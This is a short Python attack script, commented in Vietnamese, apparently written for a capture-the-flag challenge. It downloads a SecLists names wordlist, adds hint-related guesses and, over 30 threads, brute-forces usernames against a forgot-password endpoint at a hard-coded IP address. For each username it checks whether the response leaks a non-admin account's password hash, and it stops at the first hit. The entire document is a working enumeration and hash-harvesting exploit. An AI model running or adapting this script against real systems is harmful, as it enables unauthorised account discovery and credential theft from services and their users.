import requests
import concurrent.futures

URL = "http://23.179.17.92:5000/forgot-password"

print("[*] Đang tải wordlist Names từ SecLists...")
wordlist_url = "https://raw.githubusercontent.com/danielmiessler/SecLists/master/Usernames/Names/names.txt"
try:
    words = requests.get(wordlist_url).text.splitlines()
except Exception as e:
    print(f"[-] Lỗi tải wordlist: {e}")
    exit(1)

# Bổ sung thêm một số username phổ biến hoặc liên quan đến hint (erin, hamilton...)
custom_words =[
    "admin", "administrator", "bankroll", "user", "test", 
    "aaron", "burr", "alexander", "washington", "jefferson"
]
words.extend(custom_words)

# Loại bỏ các từ trùng lặp và chuyển thành chữ thường
words = list(set([w.strip().lower() for w in words if w.strip()]))
print(f"[*] Tổng số username cần thử: {len(words)}")

def check_user(username):
    try:
        res = requests.post(URL, json={"username": username}, timeout=5)
        # Nếu tài khoản tồn tại, server sẽ trả về HTTP 200 OK
        if res.status_code == 200:
            data = res.json()
            # Bỏ qua tài khoản svc_admin vì tài khoản admin không bị lộ password_hash
            if data.get("account", {}).get("role") != "admin":
                print(f"\n[+] TÌM THẤY USERNAME HỢP LỆ: {username}")
                print(f"[+] Dữ liệu trả về: {data}")
                return username
    except Exception:
        pass
    return None

print("[*] Đang tiến hành dò quét (sử dụng 30 luồng)...")
with concurrent.futures.ThreadPoolExecutor(max_workers=30) as executor:
    # Quét toàn bộ wordlist
    for result in executor.map(check_user, words):
        if result:
            print("\n[!] Đã tìm thấy tài khoản có chứa mã băm. Dừng quét!")
            # Ngắt các luồng còn lại để tiết kiệm tài nguyên
            executor.shutdown(wait=False, cancel_futures=True)
            break

print("[*] Quá trình fuzzing hoàn tất.")